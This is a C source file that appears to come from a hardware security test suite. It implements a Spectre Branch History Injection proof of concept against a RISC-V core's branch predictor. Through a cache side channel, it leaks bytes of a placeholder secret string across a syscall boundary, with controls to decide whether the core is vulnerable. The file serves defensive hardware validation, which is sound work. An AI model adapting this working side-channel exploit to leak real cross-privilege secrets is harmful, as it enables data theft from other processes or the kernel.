/**
 * spectre-bhi: Branch History Injection (Spectre-BHB / BHI).
 *
 * BHI exploits the fact that branch-history state is shared across contexts
 * even when branch-target state is isolated.  The core keeps no ASID/privilege
 * tag on its GHR/PHR and never clears them on context switch
 * (RAPT_SFENCE_KEEP_STATE=3), so an attacker can inject a branch history that
 * makes a victim indirect branch alias an attacker-trained ITT entry
 * (idx = pc[5:1]^fold[4:0], fold = ghr[13:0]^ghr[27:14]).  The attacker primes
 * the history with a fixed branch chain, trains the shared ITT entry to a
 * gadget, crosses a syscall boundary, and the victim's indirect branch
 * transiently redirects to it.  On the current RV64 preset PcIsolation
 * (rapt_bpu.sv) also tags ITT entries with the VA MSB, separating the user and
 * kernel halves, so a cross-privilege alias must additionally match that bit;
 * the positive control reports INCONCLUSIVE if the channel cannot be validated.
 * Multi-byte: the gadget leaks secret_str[leak_index].
 *
 * Transient isolation: training the attacker site architecturally executes its
 * gadget, so probe[secret] is evicted from L1D AFTER training and BEFORE the
 * trigger with unrolled congruent loads (no branches, so the injected GHR and
 * the ITT redirect survive).  Scoring is L1-only: the inclusive L2 copy of the
 * training residue remains, so only a transient L1 refill counts.  The null arm
 * trains to gadget_null for specificity.
 */
#include "bench.h"

#ifndef SECURITY_ATTACK_ROUNDS
#define SECURITY_ATTACK_ROUNDS 60
#endif
#ifndef SECURITY_SECRET_LEN
#define SECURITY_SECRET_LEN 8
#endif
#define TRAIN_ROUNDS 30

static uint8_t probe_array[SC_PROBE_ENTRIES * SC_PROBE_STRIDE]
    __attribute__((aligned(SC_PAGE_BYTES)));
static const char secret_str[] = "The Magic Words are Squeamish Ossifrage.";
static volatile uint32_t leak_index;

__attribute__((noinline))
static void gadget_secret(void) {
  volatile uint8_t t =
      probe_array[(uintptr_t)(uint8_t)secret_str[leak_index] * SC_PROBE_STRIDE];
  (void)t;
}
__attribute__((noinline))
static void gadget_null(void) {
  volatile uint8_t t = probe_array[0];
  (void)t;
}
__attribute__((noinline))
static void benign(void) { /* minimal architectural call target */ }

static void *tgt_attack;
static void *tgt_victim;
static sc_alias_t al;

static inline void ctx_syscall(void) {
#if defined(SC_POSIX_OS)
  (void)getpid();
#else
  register long a7 asm("a7") = 172; /* getpid: harmless U->S/M->U round trip */
  register long a0 asm("a0") = 0;
  asm volatile("ecall" : "+r"(a0) : "r"(a7) : "memory");
#endif
}

/* Inject a fixed branch history (the BHI primitive): a chain of taken
 * branches populates GHR/PHR with an attacker-controlled value. */
static void inject_history(void) {
  sc_hist_prime();
}

static void inject_round(const sc_geom_t *g) {
  sc_evict_capacity(g);
  volatile uint8_t sink = (uint8_t)secret_str[leak_index];
  (void)sink;
  sc_fence();
  inject_history();
  al.b(&tgt_victim);          /* populate victim BTB INDR entry */
  for (int t = 0; t < TRAIN_ROUNDS; t++) {
    inject_history();         /* attacker-controlled history */
    al.a(&tgt_attack);        /* train shared ITT entry to gadget */
  }
  sc_evict_l1_line(&probe_array[(uintptr_t)(uint8_t)secret_str[leak_index]
                                * SC_PROBE_STRIDE], g);
  ctx_syscall();              /* cross-context: history must survive */
  inject_history();
  al.b(&tgt_victim);          /* victim mispredicts under injected history */
  sc_fence();
}

static int read_byte(int idx, const sc_geom_t *g, uint32_t tries,
                     uint32_t *score) {
  leak_index = (uint32_t)idx;
  tgt_attack = (void *)gadget_secret;
  tgt_victim = (void *)benign;
  sc_score_t atk;
  sc_score_reset(&atk);
  for (uint32_t t = 0; t < tries; t++) {
    inject_round(g);
    sc_probe_array_l1(probe_array, g, &atk, 0x2222 + t);
    atk.rounds++;
  }
  int best = sc_argmax(&atk);
  *score = atk.hits[best];
  return best;
}

int main(void) {
  if (sc_time_selfcheck("spectre-bhi") != 0)
    return 1;
  sc_geom_t g;
  sc_calibrate(&g);
  if (sc_evict_selftest(&g) != 0) {
    printf("SCRESULT spectre-bhi ERROR reason=evict\n");
    return 1;
  }
  if (sc_alias_make(&al, SC_DELTA_ITT, sc_itt_stub, sc_itt_stub_len()) != 0) {
    printf("SCRESULT spectre-bhi SKIP reason=no-alias-arena\n");
    return 0;
  }
  for (int i = 0; i < SC_PROBE_ENTRIES; i++)
    probe_array[(uintptr_t)i * SC_PROBE_STRIDE] = 0;
  sc_fence();
  uint32_t R = SECURITY_ATTACK_ROUNDS;
  leak_index = 0;
  int expect = (uint8_t)secret_str[0];

  sc_score_t pos;
  sc_score_reset(&pos);
  for (uint32_t r = 0; r < R; r++) {
    sc_evict_capacity(&g);
    sc_fence();
    gadget_secret();
    sc_fence();
    sc_probe_array_pos_l1(probe_array, &g, &pos, 0xb0b + r, expect);
    pos.rounds++;
  }
  int pos_ok = sc_pos_ok(&pos, expect, R);
  /* Injection control: same-site indirect misprediction certifies the
   * redirect+window machinery (the syscall boundary keeps predictor state, so
   * the ITT redirect must still fire); failure => INCONCLUSIVE, not immunity. */
  int inj_ok = sc_inject_pos_l1(al.a, gadget_secret, benign, probe_array, &g,
                                expect, R);
  int ctrl_ok = pos_ok && inj_ok;
  printf("[spectre-bhi] controls probe=%d inject=%d\n", pos_ok, inj_ok);

  uint8_t recovered[SECURITY_SECRET_LEN];
  uint32_t scores[SECURITY_SECRET_LEN];
  int matched = 0;
  printf("[spectre-bhi] leaking %d bytes via history injection:\n",
         SECURITY_SECRET_LEN);
  for (int i = 0; i < SECURITY_SECRET_LEN; i++) {
    int got = read_byte(i, &g, R, &scores[i]);
    recovered[i] = (uint8_t)got;
    int ok = (got == (uint8_t)secret_str[i]);
    matched += ok;
    printf("  [%2d] want=0x%02x got=0x%02x score=%u/%u %s\n",
           i, (uint8_t)secret_str[i], got, (unsigned)scores[i],
           (unsigned)R, ok ? "OK" : "miss");
  }

  leak_index = 0;
  sc_score_t atk, nul;
  sc_score_reset(&atk);
  sc_score_reset(&nul);
  for (uint32_t r = 0; r < R; r++) {
    tgt_attack = (void *)gadget_secret;
    tgt_victim = (void *)benign;
    inject_round(&g);
    sc_probe_array_l1(probe_array, &g, &atk, 0x2222 + r);
    atk.rounds++;
    tgt_attack = (void *)gadget_null;
    inject_round(&g);
    sc_probe_array_l1(probe_array, &g, &nul, 0x3333 + r);
    nul.rounds++;
  }
  sc_decision_t d = sc_decide(&atk, &nul, expect, ctrl_ok);
  sc_result_inj("spectre-bhi", &d, pos_ok, inj_ok, expect, R, &g);
  int multibit_ok = ctrl_ok && matched >= (SECURITY_SECRET_LEN + 1) / 2;
  printf("SCRESULT spectre-bhi-multibit %s pos=%d inj=%d leaked=%d/%d rounds=%u\n",
         !ctrl_ok ? "INCONCLUSIVE" : (multibit_ok ? "VULNERABLE" : "NOT_VULNERABLE"),
         pos_ok, inj_ok, matched, SECURITY_SECRET_LEN, (unsigned)R);
  printf("[spectre-bhi] recovered %d/%d bytes: ", matched, SECURITY_SECRET_LEN);
  for (int i = 0; i < SECURITY_SECRET_LEN; i++)
    putchar((recovered[i] > 31 && recovered[i] < 127) ? recovered[i] : '?');
  putchar('\n');
  if (multibit_ok || d.verdict == SC_VULNERABLE)
    printf("[spectre-bhi] VULNERABLE: branch history injection leak\n");
  else if (!ctrl_ok)
    printf("[spectre-bhi] INCONCLUSIVE: probe=%d inject=%d control failed\n",
           pos_ok, inj_ok);
  else
    printf("[spectre-bhi] NOT VULNERABLE or insufficient signal\n");
  sc_alias_free(&al);
  return 0;
}